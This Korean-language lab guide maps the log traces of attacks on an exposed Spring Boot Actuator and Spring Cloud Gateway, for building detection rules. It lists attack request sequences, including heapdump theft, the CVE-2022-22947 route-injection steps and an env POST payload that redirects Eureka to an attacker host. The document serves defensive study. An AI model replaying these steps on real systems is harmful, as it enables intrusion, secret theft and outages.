# Spring Boot Actuator 노출 공격: 서버 로그 패턴 가이드

이 문서는 Actuator 가 인터넷에 노출된 Spring Cloud Gateway 환경을 랩에서 실제로 공격했을 때
서버에 남은 로그를 단계별로 정리한 것이다. 개발자가 자기 서비스의 로그에 같은 패턴이 보이는지
확인하고, 탐지 규칙을 만드는 데 쓰는 용도다.

- 실험: 2026-12-03 09:40:33 ~ 09:46:48 UTC. 시각은 모두 UTC 다.
- 인용한 로그 줄은 로거 이름 뒤의 정렬 공백을 줄이고 긴 User-Agent 를 `…` 로 줄인 것 외에는
  그대로다. `SCANNER-UA` 는 랩 스크립트의 User-Agent(`spring-actuator-lab-scanner/1.0 …`)다.
- 공격 순서와 방법은 원본 공격 시나리오 문서(1단계 탐색 ~ 5단계 내부 서비스 호출)를 따른다.
- 원문 로그는 `evidence/` 에 있다(부록).

## 0. 먼저 볼 것

1. **모든 단계가 접속 로그(access log)에는 남는다.** 반면 애플리케이션 로그에는 흔적이 남지 않는
   단계가 많다. heapdump 탈취, 게이트웨이 라우트 조작(CVE-2022-22947), jolokia 읽기,
   서비스 ID 경로 호출, API 문서 수집은 애플리케이션 로그에 아무 줄도 남기지 않았다.
   애플리케이션 로그만 모니터링하면 이 공격은 4단계의 일부까지 보이지 않는다.
2. **접속 로그의 경로·메서드·상태 코드·응답 바이트만으로 전 단계를 탐지할 수 있다.**
   특히 응답 바이트가 중요하다. `GET /actuator/heapdump` 에 200 과 50 MB 가 함께 찍힌다.
3. **User-Agent 와 클라이언트 IP 는 판단 근거가 못 된다.** 스캐너(Nuclei)는 310건에 261가지
   브라우저 UA 를 섞어 보냈고, 랩 스크립트도 브라우저 UA 로 같은 경로를 다시 요청했다.
   감사 로그의 `remote=` 값은 클라이언트가 보낸 `X-Forwarded-For` 로 바뀐다(3.3 절).
4. **공격자가 애플리케이션 로그를 끌 수 있다.** `POST /actuator/loggers/ROOT` 로 로그를
   끄는 요청 자체가 애플리케이션 로그에서 빠졌다. 접속 로그는 애플리케이션 로거와 분리해서
   남겨야 한다.
5. **공격이 끝난 뒤에도 상태가 남는다.** 이번 실행에서는 게이트웨이가 Eureka 에 `DOWN` 으로
   등록된 채 남아 health 가 503, readiness 실패가 되었다(4.5 절). 재현 실험에서는 3회 중 2회였다.
   `health 503` 과 pod 재시작은 공격의 결과 신호다.

## 1. 실험 조건

| 항목 | 내용 |
|---|---|
| 대상 1: `gateway` | Spring Cloud Gateway 3.1.0, Spring Boot 2.6.15, Reactor Netty 1.0.32, JDK 11 |
| 대상 2: `module-svc-member` | Spring Boot 2.6.15(Tomcat), Eureka 클라이언트, springfox 3.0.0, jolokia 1.6.2 |
| 그 외 | `eureka-server`(Spring Cloud Netflix Eureka 3.1.0) |
| 취약 설정 | 양쪽 다 `management.endpoints.web.exposure.include: '*'`<br>게이트웨이: `spring.cloud.gateway.discovery.locator.enabled: true`<br>회원 서비스만: `management.endpoint.env.post.enabled: true`, `management.endpoint.shutdown.enabled: true` |
| 공격자 | 같은 클러스터의 pod(`10.233.69.79`). 게이트웨이 Service(`http://gateway:8080`)로만 접근 |
| 도구 | 랩 파이썬 스크립트(단계별), Nuclei 3.3.4 + Spring 관련 템플릿 60개 |
| 노이즈 | kubelet readiness probe 가 10초마다 `GET /actuator/health` 를 호출(UA `kube-probe/1.36`, 클라이언트 `10.233.69.1`) |

로그 소스는 다섯 가지다.

| 소스 | 내용 | 한 요청당 |
|---|---|---|
| 게이트웨이 access log | Reactor Netty 기본 access log. UA·XFF 없음 | 1줄 |
| 게이트웨이 `AUDIT` | 랩이 넣은 WebFilter 감사 로그. UA·XFF·요청 바이트 포함 | 1줄 |
| 회원 서비스 access log | Tomcat `AccessLogValve`. UA·XFF 포함 | 1줄 |
| 회원 서비스 `AUDIT` | 랩이 넣은 서블릿 필터 감사 로그 | 1줄 |
| 애플리케이션 로그 | Spring Boot 기본 출력(각 서비스), Eureka 서버 로그 | 단계에 따라 0줄 이상 |

## 2. 단계별로 어디에 남는가

| 단계 | 게이트웨이 접속 로그 | 회원 서비스 접속 로그 | 애플리케이션 로그 | Eureka 서버 로그 | 접속 로그 밖 신호 |
|---|---|---|---|---|---|
| 1단계 탐색(스크립트·Nuclei) | 남음 | 서비스 ID 경로로 전달된 것만 남음 | 없음 | 없음 | heapdump 크기의 응답 |
| 2단계 정보 수집 | 남음 | 남음 | 없음 | 없음 | |
| 3단계 heapdump 탈취 | 남음(200, 약 50 MB) | 남음 | **없음** | 없음 | 아웃바운드 50 MB |
| 4단계 CVE-2022-22947 | 남음(201·200) | 해당 없음 | **없음** | 없음 | 컨테이너 안 프로세스 실행 |
| 4단계 env POST + refresh | 남음(405·200) | 남음(200) | 남음(재초기화, 30초 주기 오류) | 남음(해제·재등록) | 회원 서비스가 공격자 서버로 콜백, 게이트웨이 health 503 |
| 4단계 jolokia | 남음 | 남음(200) | **없음** | 없음 | |
| 4단계 loggers | 남음 | 남음(204) | OFF 요청부터 사라짐 | 없음 | |
| 4단계 shutdown | 남음 | 남음(200) | 남음(Tomcat 정지) | 남음(DOWN 등록) | 컨테이너 재시작 |
| 5단계 내부 서비스 호출 | 남음 | 남음 | **없음** | 없음 | |

## 3. 로그 형식

### 3.1 게이트웨이

요청 하나에 두 줄이 남는다. Netty access log 와 감사 로그다. 둘은 같은 스레드 이름(`[or-http-epoll-1]`)과
시각으로 짝을 맞출 수 있다.

```text
2026-12-03 09:40:35.378 INFO 1 --- [or-http-epoll-1] reactor.netty.http.server.AccessLog : 10.233.69.79 - - [03/Dec/2026:09:40:35 +0000] "GET /env HTTP/1.1" 404 133 10
2026-12-03 09:40:39.177 INFO 1 --- [or-http-epoll-2] AUDIT : remote=10.233.69.79 xff="-" method=GET uri="/actuator/refresh" status=405 reqBytes=- respBytes=140 ua="SCANNER-UA" ms=4
```

| 로그 | 형식 | 비고 |
|---|---|---|
| Netty access log | `원격주소 - - [일시] "메서드 경로 HTTP/1.1" 상태 바이트 밀리초` | 일시는 초 단위. UA·XFF 없음. `200 51542350 640` 처럼 실제 전송 바이트가 나온다 |
| `AUDIT` | `remote= xff=" method= uri=" status= reqBytes= respBytes= ua=" ms=` | 밀리초 단위 시각. `reqBytes`/`respBytes` 는 Content-Length 헤더 값이라 없으면 `-` |

게이트웨이 자체의 `/actuator/**` 응답은 청크 전송이라 `AUDIT` 의 `respBytes` 가 `-` 이다
(`uri="/actuator/gateway/routes" … respBytes=-`). 크기 기반 탐지는 Netty access log 의 바이트 값을 써야 한다.

### 3.2 회원 서비스

Tomcat access log 와 감사 로그, 역시 요청당 두 줄이다.

```text
10.233.69.90 - - [03/Dec/2026:09:44:12 +0000] "POST /actuator/env HTTP/1.1" 200 75 "SCANNER-UA" "-" 118 xff=10.233.69.79
2026-12-03 09:44:12.480 INFO 1 --- [nio-8080-exec-2] AUDIT : remote=10.233.69.79 xff="-" method=POST uri="/actuator/env" status=200 reqBytes=93 respBytes=75 ua="SCANNER-UA" ms=116
```

| 로그 | 형식 | 비고 |
|---|---|---|
| Tomcat access log | `%h %l %u %t "%r" %s %b "%{User-Agent}i" "%{Referer}i" %D xff=%{X-Forwarded-For}i` | `%h` 는 TCP 피어(게이트웨이 pod IP). `%t` 는 초 단위, `%D` 는 밀리초. 본문이 없으면 `%b` 가 `-` |
| `AUDIT` | `remote= xff=" method= uri=" status= reqBytes= respBytes= ua=" ms=` | `remote` 은 XFF 에서 찾은 클라이언트 주소. `xff` 는 남아 있는 XFF(보통 `-`) |

### 3.3 읽을 때 주의할 점

**클라이언트 주소는 조작할 수 있다.** 이 랩의 두 서비스는 Kubernetes 에서 Spring Boot 가
기본으로 켜는 전달 헤더 처리를 쓴다. 확인한 내용은 다음과 같다.

| 로그 필드 | 값의 출처 | `X-Forwarded-For: 203.0.113.5` 를 보냈을 때 |
|---|---|---|
| 게이트웨이 Netty access log 첫 필드 | TCP 피어 주소 | 변하지 않음(진짜 피어) |
| 게이트웨이 `AUDIT` `remote=` | 전달 헤더가 있으면 그 주소 | `203.0.113.5` 로 기록됨 |
| 회원 서비스 Tomcat `%h` | TCP 피어 주소 | 변하지 않음(게이트웨이 pod IP) |
| 회원 서비스 `AUDIT` `remote=` | XFF 에서 찾은 클라이언트 주소 | `203.0.113.5` 로 기록됨 |

메커니즘은 배포한 JAR 에서 확인했다. Spring Boot 2.6.15 의 `NettyWebServerFactoryCustomizer.getOrDeduceUseForwardHeaders()`
는 `server.forward-headers-strategy` 설정이 없으면 `CloudPlatform.getActive(env).isUsingForwardHeaders()`
를 따르고, 이 메서드는 항상 `true` 를 돌려준다. pod 에는 `KUBERNETES_SERVICE_HOST` 가 있으므로
플랫폼이 Kubernetes 로 감지되어 전달 헤더 처리가 켜진다. 회원 서비스는 같은 실행에서
`o.apache.catalina.valves.RemoteIpValve : Incoming request … with originalRemoteAddr [10.233.69.…]`
DEBUG 줄이 남아 `RemoteIpValve` 가 동작 중인 것을 확인했다.

게이트웨이를 거치면 값이 한 번 더 붙는다. 실험에서 게이트웨이로 `X-Forwarded-For: 203.0.113.9` 를
보내 회원 서비스의 Tomcat access log 에는 `xff=203.0.113.9,203.0.113.9` 가 찍혔다. 게이트웨이가
자기가 본 클라이언트 주소(이미 조작된 값)를 덧붙였기 때문이다.

따라서 IP 기반 차단·집계는 TCP 피어 주소와 XFF 를 함께 봐야 하고, 게이트웨이 앞단에서 XFF 를
덮어쓰지 않는 한 `remote=` 은 신뢰할 수 없다.

**게이트웨이의 자기 자신 호출.** `GET /gateway/actuator/` 는 게이트웨이가 자기 Service 로 다시
보내는 요청이다. 요청 하나에 줄 네 개가 남고, 안쪽 요청은 Netty access log 와 `AUDIT` 의 주소가
다르다.

```text
2026-12-03 09:40:39.796 INFO 1 --- [or-http-epoll-1] reactor.netty.http.server.AccessLog : 10.233.69.90 - - [03/Dec/2026:09:40:39 +0000] "GET /actuator/ HTTP/1.1" 200 1962 3
2026-12-03 09:40:39.797 INFO 1 --- [or-http-epoll-1] AUDIT : remote=10.233.69.79 xff="10.233.69.79" method=GET uri="/actuator/" status=200 reqBytes=0 respBytes=1962 ua="SCANNER-UA" ms=2
2026-12-03 09:40:39.799 INFO 1 --- [or-http-epoll-4] AUDIT : remote=10.233.69.79 xff="-" method=GET uri="/gateway/actuator/" status=200 reqBytes=- respBytes=1962 ua="SCANNER-UA" ms=27
2026-12-03 09:40:39.799 INFO 1 --- [or-http-epoll-4] reactor.netty.http.server.AccessLog : 10.233.69.79 - - [03/Dec/2026:09:40:39 +0000] "GET /gateway/actuator/ HTTP/1.1" 200 1962 28
```

안쪽 줄만 보면 공격자가 게이트웨이에 직접 `/actuator/` 를 요청한 것과 구분이 안 된다.
구분할 수 있는 흔적은 `xff` 에 값이 있는데 그 값이 `remote` 과 같다는 것, `reqBytes=0` 인 것
(직접 요청은 `-`), 그리고 1~3 밀리초 앞서 `/gateway/…` 요청이 있다는 것이다.

**Tomcat access log 는 몰아서 기록된다.** 회원 서비스의 heapdump 응답은 요청 시각 09:44:04 인데
수집 시각은 09:44:09 였다. 09:46:31 의 10줄은 모두 09:46:32.460 에 한꺼번에 기록됐다.
 줄 안의 `%t` 는 초 단위라 정밀한 순서가 필요하면 `AUDIT` 의 시각을 써야 한다.

**`kubectl logs --timestamps` 의 시각은 수집 시각이다.** 로그 수집기의 로컬 시간대(`+09:00`)로
표시되며 사건 시각이 아니다. 정렬에는 애플리케이션이 찍은 시각을 쓴다.

## 4. 단계별 패턴

### 4.1 1단계: 탐색

공격자는 Actuator·API 문서 경로에 대량 요청을 보내 열려 있는 것을 가린다. 랩에서는 세 번을
돌렸다. 스크립트로 41개 경로를 3회, 같은 경로를 브라우저 UA 로 1회, 그리고 Nuclei 60개 템플릿.

| 실행 | 시각 | 요청 | 10초 최다 | 경로 가지 수 | 상태 코드 | 응답 합계 |
|---|---|---|---|---|---|---|
| 스크립트 3회 | 09:40:33–09:40:51 | 138 | 78 | 45 | 2xx 54, 4xx 84 | 162.9 MB |
| 브라우저 UA 1회 | 09:40:52–09:40:58 | 46 | 46 | 45 | 2xx 18, 4xx 28 | 53.8 MB |
| Nuclei | 09:41:03–09:41:10 | 310 | 281 | 221 | 2xx 15, 4xx 295 | 0.6 MB |

건수·경로 가지 수는 접속 로그 기준이고 kubelet probe 는 뺐다. 게이트웨이 자기 자신 호출의 안쪽 줄과
서비스 ID 경로로 전달된 회원 서비스 쪽 줄이 섞여 있다. 스크립트가 보낸 경로는 41가지다.

```text
2026-12-03 09:40:35.378 INFO 1 --- [or-http-epoll-1] reactor.netty.http.server.AccessLog : 10.233.69.79 - - [03/Dec/2026:09:40:35 +0000] "GET /env HTTP/1.1" 404 133 10
2026-12-03 09:40:39.177 INFO 1 --- [or-http-epoll-2] AUDIT : remote=10.233.69.79 xff="-" method=GET uri="/actuator/refresh" status=405 reqBytes=- respBytes=140 ua="SCANNER-UA" ms=4
2026-12-03 09:40:34.997 INFO 1 --- [or-http-epoll-3] AUDIT : remote=10.233.69.79 xff="-" method=GET uri="/module-svc-member/actuator/" status=200 reqBytes=- respBytes=2040 ua="SCANNER-UA" ms=258
2026-12-03 09:40:37.776 INFO 1 --- [or-http-epoll-1] reactor.netty.http.server.AccessLog : 10.233.69.79 - - [03/Dec/2026:09:40:37 +0000] "GET /actuator/heapdump HTTP/1.1" 200 51542350 640
```

- 닫힌 경로는 404, 열린 경로는 200 이 짧은 시간에 섞여 나온다. 404 비율은 스크립트 61%,
  Nuclei 95% 다.
- `GET /actuator/refresh` 의 405 는 엔드포인트가 존재하고 POST 만 받는다는 뜻이다. 공격자에게는
  다음 목표를 알려주는 응답이다.
- **탐색 단계에서 이미 heapdump 가 나갔다.** 네 번의 스캔 실행이 각각 `GET /actuator/heapdump`
  를 200 으로 받았고 크기는 51.5 MB ~ 55.3 MB 였다(388~640 ms). heapdump 하나만으로
  스캔 단계에서 사고로 올릴 수 있다.
- 서비스 ID 경로(`/module-svc-member/actuator/`)도 200 이다. 게이트웨이가 Eureka 등록 이름으로
  라우팅해 준다는 뜻이고, 회원 서비스의 접속 로그에도 같은 요청이 남는다.
- **UA 로는 스캐너를 골라낼 수 없다.** Nuclei 는 310건에 261가지 브라우저 UA 를 섞어 보냈다.
  랩 스크립트의 브라우저 UA 재요청(46건)도 같은 경로를 일반 Chrome UA 로 불렀다.
- 이 창에서 맞은 템플릿은 15개(`springboot-heapdump` critical, `springboot-gateway` medium,
  `CVE-2018-1273`, `jolokia_info_disclosure` 등)다. Nuclei 도 `POST /actuator/env` 를 보냈고
  405 를 받았다.

```text
2026-12-03 09:40:52.111 INFO 1 --- [or-http-epoll-1] AUDIT : remote=10.233.69.79 xff="-" method=GET uri="/actuator" status=200 reqBytes=- respBytes=1962 ua="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36" ms=2
2026-12-03 09:41:03.764 INFO 1 --- [or-http-epoll-3] AUDIT : remote=10.233.69.79 xff="-" method=GET uri="/api/swagger-ui.html" status=404 reqBytes=- respBytes=284 ua="Mozilla/5.0 (Kubuntu; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0" ms=96
2026-12-03 09:41:03.765 INFO 1 --- [or-http-epoll-2] AUDIT : remote=10.233.69.79 xff="-" method=GET uri="/api/swagger.yml" status=404 reqBytes=- respBytes=284 ua="Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Safari/605.1.54" ms=97
2026-12-03 09:41:07.686 INFO 1 --- [or-http-epoll-4] AUDIT : remote=10.233.69.79 xff="-" method=POST uri="/actuator/env" status=405 reqBytes=363 respBytes=137 ua="Mozilla…" ms=1
```

애플리케이션 로그에는 아무것도 남지 않는다.

### 4.2 2단계: 정보 수집

열려 있는 엔드포인트를 읽는다. 38건, 1.6초. 응답 합계 0.76 MB.

| 요청 | 상태 | 크기 | 공격자가 얻은 것 |
|---|---|---|---|
| `GET /actuator/info` | 200 | 263 B | 빌드 버전, Git 커밋 |
| `GET /actuator/env` | 200 | 9,434 B | 설정 전체. 비밀값은 `******` 로 가려짐 |
| `GET /module-svc-member/actuator/env` | 200 | 11,858 B | 같은 형식. 회원 서비스 쪽 키가 더 많다 |
| `GET /actuator/beans` | 200 | 166,819 B | 빈 목록. 이 단계에서 가장 큰 응답 |
| `GET /actuator/gateway/routes` | 200 | 589 B | 라우트 목록. 4단계의 재료 |
| `GET /v3/api-docs`, `/swagger-resources` | 200 | | 회원 서비스 API 목록 |
| `GET /actuator/beans`, `configprops`, `mappings`, `threaddump`, `loggers`, `metrics`, `conditions` | 200 | | 내부 구조 |

가려진 비밀값은 3단계 heapdump 에서 평문으로 드러난다. 애플리케이션 로그에는 남지 않는다.

### 4.3 3단계: 탈취(heapdump)

```text
2026-12-03 09:44:02.954 INFO 1 --- [or-http-epoll-4] reactor.netty.http.server.AccessLog : 10.233.69.79 - - [03/Dec/2026:09:44:02 +0000] "GET /actuator/heapdump HTTP/1.1" 200 53160427 480
2026-12-03 09:44:02.954 INFO 1 --- [or-http-epoll-4] AUDIT : remote=10.233.69.79 xff="-" method=GET uri="/actuator/heapdump" status=200 reqBytes=- respBytes=53160427 ua="SCANNER-UA" ms=479
10.233.69.90 - - [03/Dec/2026:09:44:04 +0000] "GET /actuator/heapdump HTTP/1.1" 200 50512030 "SCANNER-UA" "-" 678 xff=10.233.69.79
2026-12-03 09:44:04.676 INFO 1 --- [nio-8080-exec-4] AUDIT : remote=10.233.69.79 xff="-" method=GET uri="/actuator/heapdump" status=200 reqBytes=0 respBytes=50512030 ua="SCANNER-UA" ms=677
```

- 게이트웨이 힙 53,160,427 바이트(480 ms), 회원 서비스 힙 50,512,030 바이트(678 ms).
- 회원 서비스는 서비스 ID 경로(`GET /module-svc-member/actuator/heapdump`)로 받았다. 게이트웨이와
  회원 서비스 접속 로그 양쪽에 한 줄씩 남는다.
- 애플리케이션 로그에는 아무것도 남지 않는다. 0.7초 동안 50 MB 가 나간 것을 접속 로그의
  상태 코드와 바이트 값만 알려준다.
- 힙 안에서 평문으로 확인된 값: DB 비밀번호, API 키, JWT 서명 키, 클라우드 자격 증명,
  발급된 JWT 3개, DB 호스트, 이메일·전화번호·이름. 힙 크기는 덤프할 때마다 조금씩 다르다
  (51.5 ~ 55.3 MB). 크기로 필터링하지 말고 경로로 보라.

### 4.4 4단계: RCE(CVE-2022-22947)

게이트웨이 라우트에 SpEL 을 넣어 명령을 실행한다. 13건, 0.5초, 모두 2xx 다.

| 순서 | 요청 | 상태 | 비고 |
|---|---|---|---|
| 1 | `GET /actuator/gateway/routes` | 200, 589 B | 기존 라우트 확인 |
| 2 | `POST /actuator/gateway/routes/lab-nuhayh` | 201, 요청 423 B | 악성 라우트 추가 |
| 3 | `POST /actuator/gateway/refresh` | 200, 82 ms | SpEL 평가 |
| 4 | `GET /actuator/gateway/routes` | 200, **942 B** | 명령 출력이 응답 헤더 값으로 들어 있음 |
| 5 | `DELETE /actuator/gateway/routes/lab-nuhayh`, `POST /actuator/gateway/refresh` | 200, 200 | 랩 정리. 실제 공격자는 남길 수 있다 |
| 6 | `POST /actuator/gateway/routes/lab-eureka`, `POST /actuator/gateway/refresh` | 201, 200 | 내부 서비스로 가는 라우트 추가 |
| 7 | `GET /lab-eureka/` | 200, 5,283 B, 314 ms | Eureka 대시보드가 게이트웨이 밖으로 노출됨 |

```text
2026-12-03 09:44:06.671 INFO 1 --- [or-http-epoll-1] reactor.netty.http.server.AccessLog : 10.233.69.79 - - [03/Dec/2026:09:44:06 +0000] "POST /actuator/gateway/routes/lab-nuhayh HTTP/1.1" 201 0 17
2026-12-03 09:44:06.671 INFO 1 --- [or-http-epoll-1] AUDIT : remote=10.233.69.79 xff="-" method=POST uri="/actuator/gateway/routes/lab-nuhayh" status=201 reqBytes=423 respBytes=0 ua="SCANNER-UA" ms=16
2026-12-03 09:44:06.756 INFO 1 --- [or-http-epoll-2] AUDIT : remote=10.233.69.79 xff="-" method=POST uri="/actuator/gateway/refresh" status=200 reqBytes=0 respBytes=0 ua="SCANNER-UA" ms=82
2026-12-03 09:44:06.759 INFO 1 --- [or-http-epoll-3] reactor.netty.http.server.AccessLog : 10.233.69.79 - - [03/Dec/2026:09:44:06 +0000] "GET /actuator/gateway/routes HTTP/1.1" 200 942 1
2026-12-03 09:44:07.096 INFO 1 --- [or-http-epoll-1] AUDIT : remote=10.233.69.79 xff="-" method=GET uri="/lab-eureka/" status=200 reqBytes=- respBytes=- ua="SCANNER-UA" ms=314
```

- 실행 결과는 `uid=0(root)` 였다. 컨테이너가 root 로 돌고 있었다.
- **애플리케이션 로그에는 아무것도 남지 않는다.** 명령 실행, 라우트 추가, refresh 어느 것도
  로그 줄을 만들지 않았다. 접속 로그의 `POST /actuator/gateway/**` 만이 흔적이다.
- `GET /actuator/gateway/routes` 응답 크기가 589 B 에서 942 B 로 늘어나는 것도 흔적이다.
  라우트 목록에 공격자의 라우트가 추가된 것이다.
- 라우트 ID(`lab-nuhayh`)는 공격자가 정하는 값이다. 경로 전체를 패턴으로 쓰지 말고
  `/actuator/gateway/routes/` 접두와 메서드로 보라.

### 4.5 4단계: `/actuator/env` POST + `/actuator/refresh` 체인

실행 중인 설정을 바꾸고 refresh 로 적용한다. 랩에서는 회원 서비스의 Eureka 주소를 공격자 서버로
바꿔 콜백을 받는 데까지 확인했다(역직렬화 RCE 완결은 검증하지 않았다).

**접속 로그.** 9건.

```text
2026-12-03 09:44:09.116 INFO 1 --- [or-http-epoll-1] AUDIT : remote=10.233.69.79 xff="-" method=POST uri="/actuator/env" status=405 reqBytes=47 respBytes=137 ua="SCANNER-UA" ms=1
2026-12-03 09:44:12.358 INFO 1 --- [or-http-epoll-2] reactor.netty.http.server.AccessLog : 10.233.69.79 - - [03/Dec/2026:09:44:09 +0000] "POST /actuator/refresh HTTP/1.1" 200 2 3240
2026-12-03 09:44:12.482 INFO 1 --- [or-http-epoll-3] AUDIT : remote=10.233.69.79 xff="-" method=POST uri="/module-svc-member/actuator/env" status=200 reqBytes=93 respBytes=75 ua="SCANNER-UA" ms=121
2026-12-03 09:44:13.121 INFO 1 --- [or-http-epoll-4] AUDIT : remote=10.233.69.79 xff="-" method=POST uri="/module-svc-member/actuator/refresh" status=200 reqBytes=0 respBytes=2 ua="SCANNER-UA" ms=635
```

- 게이트웨이는 `POST /actuator/env` 가 405 다(`management.endpoint.env.post.enabled` 기본값 false).
  405 라도 시도했다는 것은 남는다. 회원 서비스는 200 이다.
- `reqBytes=93` 은 `{"name":"eureka.client.serviceUrl.defaultZone","value":"http://10.233.69.79:8081/xstream"}` 다.
- `POST /actuator/refresh` 의 응답은 2바이트이고 0.6 ~ 3.2초 걸린다. Eureka 클라이언트를
  내렸다 다시 만드는 시간이다. 같은 경로의 GET 은 405 다.

**애플리케이션 로그(회원 서비스).** refresh 마다 Eureka 클라이언트가 내려가고 다시 만들어진다.

```text
2026-12-03 09:44:12.667 INFO 1 --- [nio-8080-exec-4] com.netflix.discovery.DiscoveryClient : Shutting down DiscoveryClient ...
2026-12-03 09:44:13.082 INFO 1 --- [nio-8080-exec-4] com.netflix.discovery.DiscoveryClient : Unregistering ...
2026-12-03 09:44:13.092 INFO 1 --- [nio-8080-exec-4] com.netflix.discovery.DiscoveryClient : Completed shut down of DiscoveryClient
2026-12-03 09:44:13.094 INFO 1 --- [nio-8080-exec-4] o.s.c.n.eureka.InstanceInfoFactory : Setting initial instance status as: STARTING
2026-12-03 09:44:13.110 WARN 1 --- [nio-8080-exec-4] c.n.d.s.t.d.RetryableEurekaHttpClient : Request execution failure with status code 404; retrying on another server if available
```

- `Shutting down DiscoveryClient ...` 다음에 `Setting initial instance status as: STARTING` 가
  배포나 재시작 없이 나오면 refresh 다. 스레드 이름이 요청 스레드(`nio-8080-exec-4`)인 것도
  힌트다. 정상 기동 때는 `[ main]` 이다.
- 공격자 서버가 404 로 답하는 동안에는 `Request execution failure with status code 404` 가
  30초마다 반복된다(09:44:13.110, 09:44:43.127, 09:45:13.141). **이 줄에는 접속 주소가 없다.**
  로그만 보면 Eureka 서버 응답이 이상한 것으로 보인다.
- 공격자 서버가 사라진 뒤에는 주소와 스택 트레이스가 함께 나온다. 검증 실행에서는 30초마다
  INFO·WARN 약 100줄, 2시간에 5.8 MB 가 쌓였다(`evidence/validation-run/README.md`).

**Eureka 서버 로그.**

```text
2026-12-03 09:44:13.086 INFO 1 --- [nio-8761-exec-9] c.n.e.registry.AbstractInstanceRegistry : Cancelled instance MODULE-SVC-MEMBER/module-svc-member-86968548bb-nx7h8:module-svc-member:8080 (replication=false)
2026-12-03 09:44:14.064 INFO 1 --- [nio-8761-exec-1] c.n.e.registry.AbstractInstanceRegistry : Registered instance MODULE-SVC-MEMBER/module-svc-member-86968548bb-nx7h8:module-svc-member:8080 with status UP (replication=true)
```

인스턴스가 해제됐다가 1초 뒤 같은 인스턴스가 다시 등록됐다. 배포 없이 `Cancelled` 와 `Registered` 가
이어서 나오는 것은 refresh 의 흔적이다. 이번 실행에서는 이 재등록 덕에 게이트웨이 경로가
살아 있었고, 되돌리기 요청이 200 을 받았다. 검증 실행에서는 재등록이 없어 게이트웨이 경로가
404 가 됐다. 어느 쪽이 되는지는 타이밍에 달려 있다.

**네트워크.** 회원 서비스 pod(`10.233.69.91`)이 공격자 서버(`:8081`)로 11건을 보냈다.
`GET /xstream/apps/`, 등록, 하트비트이고 UA 는 `Apache-HttpClient/4.5.14 (Java/11.0.33.1)` 다.
서비스 pod 가 Eureka 서버가 아닌 곳으로 이런 요청을 보내는 것은 접속 로그에 안 잡히는
유일한 흔적이라 네트워크 쪽 탐지가 필요하다.

**부수 효과: 게이트웨이가 `DOWN` 으로 등록된 채 남음.** 게이트웨이 자체에 대한 refresh 만으로
게이트웨이의 Eureka 등록이 `DOWN` 이 됐고, 그대로 복구되지 않았다. 게이트웨이 애플리케이션 로그:

```text
2026-12-03 09:44:12.353 INFO 1 --- [oundedElastic-1] o.s.c.n.e.s.EurekaServiceRegistry : Unregistering application GATEWAY with eureka with status DOWN
2026-12-03 09:44:12.353 INFO 1 --- [oundedElastic-1] com.netflix.discovery.DiscoveryClient : Saw local status change event StatusChangeEvent [timestamp=1796291052353, current=DOWN, previous=STARTING]
2026-12-03 09:44:12.353 INFO 1 --- [oundedElastic-1] o.s.c.n.e.s.EurekaServiceRegistry : Registering application GATEWAY with eureka with status UP
2026-12-03 09:44:12.353 INFO 1 --- [oundedElastic-1] com.netflix.discovery.DiscoveryClient : Saw local status change event StatusChangeEvent [timestamp=1796291052353, current=UP, previous=DOWN]
2026-12-03 09:44:12.353 INFO 1 --- [nfoReplicator-0] com.netflix.discovery.DiscoveryClient : Saw local status change event StatusChangeEvent [timestamp=1796291052353, current=DOWN, previous=UP]
2026-12-03 09:44:12.353 WARN 1 --- [nfoReplicator-0] c.n.discovery.InstanceInfoReplicator : Ignoring onDemand update due to rate limiter
2026-12-03 09:44:12.354 INFO 1 --- [nfoReplicator-0] com.netflix.discovery.DiscoveryClient : DiscoveryClient_GATEWAY/gateway-7474579f44-pdwxt:gateway:8080: registering service...
```

| 시각(UTC) | 관찰 |
|---|---|
| 09:44:12.365 | Eureka 서버: `Registered instance GATEWAY/… with status DOWN` |
| 09:44:44 부터 | 게이트웨이 readiness probe(`GET /actuator/health`)가 503(본문 901바이트). 본문은 `"eureka":{"description":"Remote status from Eureka server","status":"DOWN"}`. 09:46:44 까지 13회 기록 |
| 09:47:34 | pod `Ready=False`. Service 에서 빠져 `gateway:8080` 이 연결 거부 |
| 10:08 | 레지스트리 조회: `GATEWAY … status=DOWN lastUpdated=09:44:12Z` |
| 10:10:42 | 운영자가 재시작해서 복구(`UP`) |

이 상태에서는 readiness probe 실패와 kubelet 이 기록한 `Unhealthy` 이벤트, Eureka 대시보드의
`DOWN` 표시가 보인다. 공격 직후라면 이 신호들을 함께 확인해야 한다. 재시작만으로는 원인이
사라지지 않는다.

**재현 실험(2026-12-04, `scripts/experiment_refresh.sh`).** `POST /actuator/refresh` 한 건만
게이트웨이에 보내고 90초간 레지스트리·health·pod 상태를 관찰했다. `Content-Type: application/json`
을 붙였고 응답은 200, 본문 `[]`, 3.2초였다. 헤더 없이 보내면 415 로 거절된다.

| 실행 | 결과 | `Registering … status UP` 직후의 로그 |
|---|---|---|
| 12-03 최종 실행(7단계) | `DOWN`. 재시작까지 26분간 유지 | 복제 스레드가 `current=DOWN, previous=UP`, rate limiter 경고 |
| 12-04 08:45 | `DOWN`. 응답 30초 뒤 health 503 | 같음 |
| 12-04 08:53 | `UP` 유지 | 없음. 바로 `UP` 으로 등록 |
| 12-04 08:48 회원 서비스(대조) | `UP` 유지 | 없음. 바로 `UP` 으로 등록 |

- **매번 일어나지는 않는다.** 게이트웨이 3회 중 2회다. refresh 때 `EurekaAutoServiceRegistration`
  이 `stop()`(`deregister`, `running=false`) 했다가 `start()`(`register`, `running=true`) 하는 사이에
  복제 스레드가 health 를 평가하면 첫 등록이 `DOWN` 으로 나간다. 그 순간 어느 health 지표가
  `DOWN` 이었는지는 확인하지 못했다.
- **한번 `DOWN` 으로 등록되면 스스로 빠져나오지 못한다.** 배포한 JAR 의 바이트코드로 확인했다.
  등록하는 인스턴스 상태는 애플리케이션 health 집계를 따르고(`EurekaHealthCheckHandler`,
  `eureka` 지표는 제외), health 의 `eureka` 지표는 서버에 등록된 자기 상태를 따른다
  (`EurekaHealthIndicator` → `eurekaClient.getInstanceRemoteStatus()`).
- health 가 503 이 되는 시점은 등록보다 약 30초 뒤다. 클라이언트가 레지스트리를 다시 조회하는
  주기다. 12-03 실행에서도 등록은 09:44:12, probe 503 은 09:44:44 부터다.
